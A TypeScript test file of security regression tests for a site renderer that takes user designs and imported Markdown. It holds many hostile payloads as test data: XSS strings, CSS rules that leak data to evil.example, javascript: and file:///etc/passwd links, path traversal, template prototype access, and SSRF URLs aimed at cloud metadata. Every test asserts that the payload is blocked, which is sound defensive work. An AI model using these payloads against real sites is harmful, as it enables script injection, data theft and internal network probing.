import { parse, type DefaultTreeAdapterTypes } from 'parse5';
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest';
import { createContentSnapshot, type ContentSnapshot } from '../src/content/index.js';
import { applyWorkspaceChanges, MAX_CHANGES } from '../src/design/changes.js';
import { loadBundledDesign } from '../src/design/defaults.js';
import {
  checkWorkspace,
  checkWorkspacePath,
  WORKSPACE_LIMITS,
  type DesignWorkspace,
} from '../src/design/workspace.js';
import type { RenderPageInput } from '../src/renderer/render-page.js';
import { createRenderer } from '../src/renderer/renderer.js';
import { createRouteManifest, findRoute, type SiteRoute } from '../src/routes/manifest.js';
import { checkStylesheet } from '../src/security/css.js';
import { DiagnosticError } from '../src/shared/diagnostics.js';
import { compileTemplates } from '../src/templates/liquid.js';
import { SITE, fixtureSnapshot } from './helpers.js';

/**
 * The mandatory security regression tests of spec §21, one group per category. Most groups
 * attack through the production path: design files and imported content go through the
 * process-isolated renderer, and the output is parsed as a browser would. Narrower cases of
 * the same rules live next to their modules (templates, CSS, render, isolation, preview).
 * Cross-tenant preview access and unauthorized generation or publish are tested in the app,
 * where sessions and blogs exist (`packages/app/tests/security.integration.test.ts`).
 */

type Element = DefaultTreeAdapterTypes.Element;
type Node = DefaultTreeAdapterTypes.ChildNode | DefaultTreeAdapterTypes.Document;

const renderer = createRenderer();
afterAll(() => renderer.close());

let content: ContentSnapshot;
let design: DesignWorkspace;
let routes: SiteRoute[];

const ATTACK = '"\'><img src=x onerror=alert(1)><script>alert(1)</script>';

beforeAll(async () => {
  content = await fixtureSnapshot();
  design = await loadBundledDesign();
  routes = createRouteManifest(content).routes;
}, 60_000);

function route(path: string, snapshot = content): SiteRoute {
  const found = findRoute(snapshot === content ? { routes } : createRouteManifest(snapshot), path);
  if (!found) throw new Error(`No route ${path}`);
  return found;
}

function withFiles(files: Record<string, string>): DesignWorkspace {
  return { files: { ...design.files, ...files } };
}

async function render(options: {
  path: string;
  files?: Record<string, string>;
  snapshot?: ContentSnapshot;
  mode?: RenderPageInput['mode'];
}): Promise<string> {
  const snapshot = options.snapshot ?? content;
  const { html } = await renderer.renderPage({
    content: snapshot,
    design: options.files ? withFiles(options.files) : design,
    route: route(options.path, snapshot),
    siteUrl: SITE,
    mode: options.mode ?? 'production',
  });
  return html;
}

async function codesOf(promise: Promise<unknown>): Promise<string[]> {
  try {
    await promise;
    return [];
  } catch (cause) {
    if (cause instanceof DiagnosticError) return cause.diagnostics.map((item) => item.code);
    throw cause;
  }
}

/** A post template with `markup` before the article. */
const postWith = (markup: string) =>
  codesOf(
    render({
      path: '/blog/first-post/',
      files: { 'templates/post.liquid': `${markup}<vibe-post-content></vibe-post-content>` },
    }),
  );

function elements(node: Node, found: Element[] = []): Element[] {
  if ('tagName' in node) found.push(node);
  const children = 'childNodes' in node ? node.childNodes : [];
  for (const child of children) elements(child as Node, found);
  // `<template>` keeps its children in a separate fragment.
  if ('content' in node && node.content) elements(node.content as unknown as Node, found);
  return found;
}

const attributeOf = (element: Element, name: string) =>
  element.attrs.find((item) => item.name === name)?.value;

const DANGEROUS_SCHEME = /^\s*(?:javascript|vbscript|data|file|blob):/iu;
const URL_ATTRIBUTES = new Set(['href', 'src', 'srcset', 'action', 'formaction', 'poster', 'ping']);

/** What a browser would execute or load from a page that the platform did not put there. */
function executable(html: string): string[] {
  const problems: string[] = [];
  let data = 0;
  for (const element of elements(parse(html))) {
    if (element.tagName === 'script') {
      // The platform's scripts are same-origin files; its one inline script is JSON-LD data.
      const src = attributeOf(element, 'src');
      if (src === undefined && attributeOf(element, 'type') === 'application/ld+json') data += 1;
      else if (!src?.startsWith('/') || src.startsWith('//'))
        problems.push(`script ${src ?? 'inline'}`);
    }
    if (['iframe', 'object', 'embed', 'base', 'frame', 'frameset'].includes(element.tagName))
      problems.push(`<${element.tagName}>`);
    if (element.tagName === 'meta') {
      const equiv = element.attrs.find((item) => item.name === 'http-equiv')?.value;
      if (equiv?.toLowerCase() === 'refresh') problems.push('meta refresh');
    }
    for (const attribute of element.attrs) {
      if (attribute.name.startsWith('on')) problems.push(`${element.tagName}[${attribute.name}]`);
      if (URL_ATTRIBUTES.has(attribute.name) && DANGEROUS_SCHEME.test(attribute.value))
        problems.push(`${element.tagName}[${attribute.name}=${attribute.value}]`);
    }
  }
  if (data > 1) problems.push(`${String(data)} JSON-LD scripts`);
  return problems;
}

async function hostileSnapshot(overrides: {
  markdown?: string;
  title?: string;
  description?: string;
  tag?: string;
}): Promise<ContentSnapshot> {
  return createContentSnapshot(
    {
      site: { title: ATTACK, description: ATTACK, language: 'en' },
      author: { name: ATTACK, bio: ATTACK },
      posts: [
        {
          slug: 'hostile',
          title: overrides.title ?? ATTACK,
          description: overrides.description ?? ATTACK,
          publishedAt: '2026-01-01T00:00:00.000Z',
          updatedAt: null,
          tags: [{ name: overrides.tag ?? ATTACK, slug: 'hostile-tag' }],
          markdown: overrides.markdown ?? 'Plain text.',
        },
      ],
    },
    { createdAt: '2026-01-01T00:00:00.000Z' },
  );
}

describe('XSS', () => {
  it('escapes hostile content in every binding of every route kind', async () => {
    const snapshot = await hostileSnapshot({});
    for (const item of createRouteManifest(snapshot).routes) {
      if (!item.path.endsWith('/')) continue;
      const html = await render({ path: item.path, snapshot });
      expect(executable(html), item.path).toEqual([]);
    }
  });

  it('keeps hostile values inert in attribute contexts a design chooses', async () => {
    const snapshot = await hostileSnapshot({ title: 'javascript:alert(1)' });
    const html = await render({
      path: '/blog/hostile/',
      snapshot,
      files: {
        'templates/post.liquid':
          '<a title="{{ post.title }}" class="{{ post.description }}" href="{{ post.url }}">' +
          '{{ post.title }}</a><vibe-post-content></vibe-post-content>',
      },
    });
    expect(executable(html)).toEqual([]);
  });

  it('refuses a template that puts a value where a URL is read', async () => {
    const snapshot = await hostileSnapshot({ title: 'javascript:alert(1)' });
    const codes = await codesOf(
      render({
        path: '/blog/hostile/',
        snapshot,
        files: {
          'templates/post.liquid':
            '<a href="{{ post.title }}">x</a><vibe-post-content></vibe-post-content>',
        },
      }),
    );
    expect(codes).toContain('html.url-not-allowed');
  });
});

describe('template prototype access', () => {
  const tryRender = async (source: string) => {
    const { templates, diagnostics } = compileTemplates({ 'page.liquid': source });
    if (!templates) return diagnostics.map((item) => item.code).join(',');
    try {
      return await templates.render('page.liquid', { post: { title: 'A' }, posts: [{}] }, {});
    } catch {
      return 'refused';
    }
  };

  it.each([
    '{{ post["constructor"] }}',
    "{{ post['__proto__'] }}",
    '{% assign key = "constructor" %}{{ post[key] }}',
    '{{ post.title.constructor }}',
    '{{ posts.first.constructor }}',
    '{{ post.hasOwnProperty }}',
    '{{ post.toString }}',
    '{{ post.valueOf }}',
    '{{ posts.size.constructor }}',
    '{{ "" | append: post.constructor }}',
    '{% for key in post %}{{ key }}{% endfor %}',
    '{{ post.__defineGetter__ }}',
    '{{ globalThis }}',
    '{{ this }}',
    '{{ require }}',
  ])('reaches no function or host object: %s', async (source) => {
    const output = await tryRender(source);
    expect(output).not.toMatch(/function|native code|\[object|Object\]/u);
  });
});

describe('template recursion', () => {
  it('refuses self, mutual and deep partial recursion before rendering', () => {
    const codes = (files: Record<string, string>) =>
      compileTemplates(files).diagnostics.map((item) => item.code);
    expect(codes({ 'a.liquid': "{% render 'a.liquid', x: 1 %}" })).toContain(
      'template.recursive-partial',
    );
    expect(
      codes({
        'a.liquid': "{% render 'b.liquid' %}",
        'b.liquid': "{% render 'c.liquid' %}",
        'c.liquid': "{% for i in (1..2) %}{% render 'a.liquid' %}{% endfor %}",
      }),
    ).toContain('template.recursive-partial');
  });

  it('refuses a design whose layout renders itself', async () => {
    const codes = await codesOf(
      render({
        path: '/',
        files: { 'layout.liquid': "{% render 'layout.liquid' %}<vibe-outlet></vibe-outlet>" },
      }),
    );
    expect(codes.length).toBeGreaterThan(0);
  });
});

describe('template path traversal', () => {
  it.each([
    '../x.css',
    'styles/../../x.css',
    'styles/./x.css',
    '/etc/x.css',
    'styles\\x.css',
    'styles/%2e%2e/x.css',
    'styles/x.css\u0000.liquid',
    'STYLES/x.css',
    '.hidden.css',
    'styles/.x.css',
    'scripts/x.js',
    'templates/x.liquid.js',
    'templates/x.html',
    'a/b/c/d/e.css',
    `${'a'.repeat(200)}.css`,
  ])('refuses the workspace path %j', (path) => {
    expect(checkWorkspacePath(path)).not.toBeNull();
    const result = applyWorkspaceChanges(design, [{ type: 'write', path, content: 'x' }]);
    expect(result.ok).toBe(false);
  });

  it.each([
    "{% render '../layout.liquid' %}",
    "{% render 'templates/../layout.liquid' %}",
    "{% render '/layout.liquid' %}",
    "{% render 'templates\\\\post.liquid' %}",
    "{% render 'manifest.json' %}",
    "{% render 'styles/theme.css' %}",
  ])('resolves no partial outside the templates: %s', async (markup) => {
    expect((await postWith(markup)).length).toBeGreaterThan(0);
  });
});

describe('CSS network exfiltration', () => {
  it.each([
    'input[value^="a"] { background: url(https://evil.example/a) }',
    'a { background: u\\72 l(https://evil.example/x) }',
    'a { background: \\75\\72\\6c(https://evil.example/x) }',
    'a { background: url( "https://evil.example/x" ) }',
    'a { background: url(\n//evil.example/x\n) }',
    'a { content: url(https://evil.example/x) }',
    'a { list-style: url(https://evil.example/x) }',
    'a { cursor: url(https://evil.example/x), auto }',
    'a { border-image: url(https://evil.example/x) 30 }',
    'a { mask-image: url(https://evil.example/x) }',
    'a { background: image-set("https://evil.example/x" 1x) }',
    'a { background: -webkit-image-set(url(https://evil.example/x) 1x) }',
    'a { background: cross-fade(url(https://evil.example/x), red 50%) }',
    'a { background: image("https://evil.example/x") }',
    'a { background: element(#x) }',
    'a { background: src("https://evil.example/x") }',
    'a { --u: url(https://evil.example/x) } b { background: var(--u) }',
    'a { background: attr(data-x url) }',
    '@import url(https://evil.example/x.css);',
    '@\\000069mport "https://evil.example/x.css";',
    '@font-face { font-family: x; src: url(https://evil.example/x.woff2) }',
    '@property --x { syntax: "<url>"; inherits: false; initial-value: url(https://evil.example/x) }',
    '@document url-prefix(https://evil.example) { a { color: red } }',
    '@-moz-document url-prefix() { a { color: red } }',
    '@namespace x url(https://evil.example);',
    '@container style(--x: url(https://evil.example/x)) { a { color: red } }',
    'a { behavior: url(x.htc) }',
  ])('blocks %s', (css) => {
    expect(checkStylesheet(css).diagnostics.length).toBeGreaterThan(0);
  });

  it('blocks the same in a style attribute and in the theme stylesheet of a page', async () => {
    expect(
      await postWith('<p style="background: u\\72 l(https://evil.example/x)">x</p>'),
    ).not.toEqual([]);
    const codes = await codesOf(
      render({
        path: '/',
        files: { 'styles/theme.css': 'a[href^="/blog/s"] { background: url(/x?s) }' },
      }),
    );
    expect(codes).toContain('css.url-not-allowed');
  });
});

describe('malicious URL schemes', () => {
  it.each([
    '<a href="JaVaScRiPt:alert(1)">x</a>',
    '<a href="java&#x09;script:alert(1)">x</a>',
    '<a href="&#106;avascript:alert(1)">x</a>',
    '<a href="&#x6A;avascript&colon;alert(1)">x</a>',
    '<a href="javascript&#0000058alert(1)">x</a>',
    '<a href="vbscript:msgbox(1)">x</a>',
    '<a href="data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;">x</a>',
    '<a href="file:///etc/passwd">x</a>',
    '<a href="blob:https://example.com/x">x</a>',
    '<a href="\\\\evil.example/x">x</a>',
    '<a href="/\\evil.example/x">x</a>',
    '<img src="data:image/svg+xml,&lt;svg onload=alert(1)&gt;" alt="">',
    '<img srcset="https://evil.example/x.png 1x" alt="">',
    '<a ping="https://evil.example/">x</a>',
    '<video poster="https://evil.example/x.png"></video>',
    '<button formaction="javascript:alert(1)">x</button>',
    '<a xlink:href="javascript:alert(1)">x</a>',
  ])('refuses %s', async (markup) => {
    expect(await postWith(markup)).not.toEqual([]);
  });

  it('allows https and mailto navigation, which loads nothing until clicked', async () => {
    expect(await postWith('<a href="https://example.com/">x</a>')).toEqual([]);
    expect(await postWith('<a href="mailto:writer@example.com">x</a>')).toEqual([]);
  });
});

describe('malicious Markdown', () => {
  it.each([
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '<iframe src="https://evil.example"></iframe>',
    '<style>body { display: none }</style>',
    '<form action="https://evil.example"><input name=p></form>',
    '<meta http-equiv="refresh" content="0;url=https://evil.example">',
    '<svg><a xlink:href="javascript:alert(1)">z</a></svg>',
    '<base href="https://evil.example/">',
    '[x](javascript:alert(1))',
    '[x](JAVASCRIPT:alert(1))',
    '[x](&#106;avascript:alert(1))',
    '[x](vbscript:msgbox(1))',
    '[x](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)',
    '<javascript:alert(1)>',
    '[x][r]\n\n[r]: javascript:alert(1)',
    '![a](data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+)',
    '![a](x.png "\\" onerror=\\"alert(1)")',
    'Text[^1]\n\n[^1]: <img src=x onerror=alert(1)>',
    '```html\n<script>alert(1)</script>\n```',
    '$\\href{javascript:alert(1)}{x}$',
    '```mermaid\ngraph TD\n  A["<img src=x onerror=alert(1)>"] --> B["<script>alert(1)</script>"]\n  click A "javascript:alert(1)"\n```',
    '```mermaid\nsequenceDiagram\n  A->>B: <svg onload=alert(1)>\n```',
  ])('imports %j as inert article HTML', async (markdown) => {
    const snapshot = await hostileSnapshot({ markdown });
    const html = await render({ path: '/blog/hostile/', snapshot });
    expect(executable(html)).toEqual([]);
  });

  it('draws a hostile Mermaid block as a diagram that passes the page check', async () => {
    const snapshot = await hostileSnapshot({
      markdown: '```mermaid\ngraph TD\n  A["<script>alert(1)</script>"] --> B\n```',
    });
    // `render` fails on any page check problem, so a page is a page the check accepted.
    const html = await render({ path: '/blog/hostile/', snapshot });
    expect(html).toMatch(/<svg [^>]*class="pele pele-flowchart"/u);
    expect(html).not.toContain('<script>alert');
  });
});

describe('component spoofing', () => {
  it.each([
    ['<vibe-post-content data-pagefind-ignore></vibe-post-content>', 'html.attribute-not-allowed'],
    ['<vibe-toc><a href="/">x</a></vibe-toc>', 'html.component-children'],
    ['<pagefind-config lang="en"></pagefind-config>', 'html.element-not-allowed'],
    ['<link rel="stylesheet" href="/assets/x.css">', 'html.element-not-allowed'],
    ['<script type="module" src="/_vibe/runtime.js"></script>', 'html.element-not-allowed'],
    ['<div data-vibe-component="post-content">fake</div>', 'html.attribute-not-allowed'],
    ['<div data-pagefind-meta="title:fake">x</div>', 'html.attribute-not-allowed'],
    ['<vibe-custom-widget></vibe-custom-widget>', 'html.component-not-allowed'],
    ['<my-element></my-element>', 'html.element-not-allowed'],
  ])('refuses %s in a design', async (markup, code) => {
    expect(await postWith(markup)).toContain(code);
  });

  it('keeps platform components in imported content as text', async () => {
    const snapshot = await hostileSnapshot({
      markdown:
        '<vibe-post-content></vibe-post-content>\n\n<vibe-toc></vibe-toc>\n\n' +
        '<div data-pagefind-body>fake</div>\n\n<pagefind-config></pagefind-config>',
    });
    const html = await render({ path: '/blog/hostile/', snapshot });
    const plain = await render({
      path: '/blog/hostile/',
      snapshot: await hostileSnapshot({ markdown: 'Plain text.' }),
    });
    const structure = (page: string) => {
      const found = elements(parse(page));
      return {
        components: found.filter((element) => element.tagName.startsWith('vibe-')).length,
        config: found.filter((element) => element.tagName === 'pagefind-config').length,
        body: found.filter((element) => attributeOf(element, 'data-pagefind-body') !== undefined)
          .length,
      };
    };
    expect(structure(html)).toEqual(structure(plain));
    expect(html).toContain('&lt;vibe-post-content&gt;');
    expect(executable(html)).toEqual([]);
  });
});

describe('resource exhaustion', () => {
  it('refuses oversized and overcrowded workspaces before compiling', () => {
    const big = 'a{color:red}\n'.repeat(WORKSPACE_LIMITS.maxFileBytes / 10);
    expect(checkWorkspace(withFiles({ 'styles/theme.css': big })).diagnostics).not.toEqual([]);
    const many: Record<string, string> = {};
    for (let index = 0; index <= WORKSPACE_LIMITS.maxFiles; index += 1)
      many[`styles/s${String(index)}.css`] = 'a{}';
    expect(checkWorkspace(withFiles(many)).diagnostics).not.toEqual([]);
    const changes = Array.from({ length: MAX_CHANGES + 1 }, (_, index) => ({
      type: 'write' as const,
      path: `styles/c${String(index)}.css`,
      content: 'a{}',
    }));
    expect(applyWorkspaceChanges(design, changes).ok).toBe(false);
  });

  it('stops runaway templates in the render process and keeps serving', async () => {
    const codes = await postWith(
      '{% for a in (1..100000) %}{% for b in (1..100000) %}x{% endfor %}{% endfor %}',
    );
    expect(codes).not.toEqual([]);
    const deep = `${'<div>'.repeat(5000)}x${'</div>'.repeat(5000)}`;
    expect(await postWith(deep)).toEqual(['html.too-deep']);
    // The pool recovers: an ordinary page still renders.
    expect(executable(await render({ path: '/' }))).toEqual([]);
  }, 60_000);
});

describe('resource exhaustion in imported notes', () => {
  const nested = {
    quotes: `${'>'.repeat(5000)} x`,
    lists: Array.from({ length: 2000 }, (_, index) => `${' '.repeat(index * 2)}- x`).join('\n'),
    emphasis: `${'*'.repeat(20_000)}x${'*'.repeat(20_000)}`,
    links: `${'['.repeat(20_000)}x${'](/)'.repeat(20_000)}`,
    'lists on one line': `${'- '.repeat(8000)}x`,
    'quotes and lists on one line': `${'> - '.repeat(6000)}x`,
    'lists indented inside a quote': Array.from(
      { length: 2000 },
      (_, index) => `> ${' '.repeat(index * 2)}- x`,
    ).join('\n'),
    'alternating emphasis': `${'*_'.repeat(8000)}x${'_*'.repeat(8000)}`,
    'links with text between': `${'[a '.repeat(8000)}x${'](/)'.repeat(8000)}`,
  };

  it.each(Object.entries(nested))(
    'keeps a note with deeply nested %s as text, quickly',
    async (_, markdown) => {
      const started = performance.now();
      const snapshot = await hostileSnapshot({ markdown });
      expect(performance.now() - started).toBeLessThan(5_000);
      expect(snapshot.posts[0]?.html.startsWith('<pre class="vibe-unformatted">')).toBe(true);
      const html = await render({ path: '/blog/hostile/', snapshot });
      expect(executable(html)).toEqual([]);
    },
    30_000,
  );

  it('shows a < in a note too complex to format once, as text', async () => {
    const { sanitizeMarkdown } = await import('../src/content/sanitize.js');
    // HackMD notes are sanitized when they are fetched, which escapes every `<` of such a note.
    const markdown = sanitizeMarkdown(`if (a < b) <script>alert(1)</script>\n\n${nested.quotes}`);
    expect(markdown).toContain('a &lt; b');
    const snapshot = await hostileSnapshot({ markdown });
    const article = snapshot.posts[0]?.html ?? '';
    expect(article).toContain('if (a &lt; b) &lt;script&gt;alert(1)&lt;/script&gt;');
    expect(article).not.toContain('&amp;lt;');
    const html = await render({ path: '/blog/hostile/', snapshot });
    expect(executable(html)).toEqual([]);
  });

  it('formats notes within the limits as usual', async () => {
    const markdown = [
      '> > > quoted three deep',
      Array.from(
        { length: 12 },
        (_, index) => `${' '.repeat(index * 2)}- level ${String(index)}`,
      ).join('\n'),
      '```yaml',
      `${' '.repeat(200)}- deep: yaml in a fence is code`,
      '```',
      '**bold** and _emphasis_',
      '- - -',
      '- - nested on one line',
      Array.from(
        { length: 500 },
        (_, index) => `- [link ${String(index)}](/p/${String(index)}/)`,
      ).join('\n'),
      '```',
      '*'.repeat(600),
      '```',
    ].join('\n\n');
    const snapshot = await hostileSnapshot({ markdown });
    const html = snapshot.posts[0]?.html ?? '';
    expect(html).not.toContain('vibe-unformatted');
    expect(html).toContain('<blockquote>');
    expect(html).toContain('<strong>bold</strong>');
    expect(html).toContain('<hr>');
  });
});

describe('SSRF', () => {
  it('fetches nothing while importing content or building pages', async () => {
    const fetch = vi.spyOn(globalThis, 'fetch');
    try {
      const snapshot = await hostileSnapshot({
        markdown:
          '![meta](http://169.254.169.254/latest/meta-data/)\n\n' +
          '![local](http://127.0.0.1:5432/)\n\n[link](http://10.0.0.1/admin)',
      });
      const html = await render({ path: '/blog/hostile/', snapshot });
      expect(fetch).not.toHaveBeenCalled();
      // Article images stay as written for the reader's browser, which the page's policy limits.
      expect(executable(html)).toEqual([]);
    } finally {
      fetch.mockRestore();
    }
  });
});
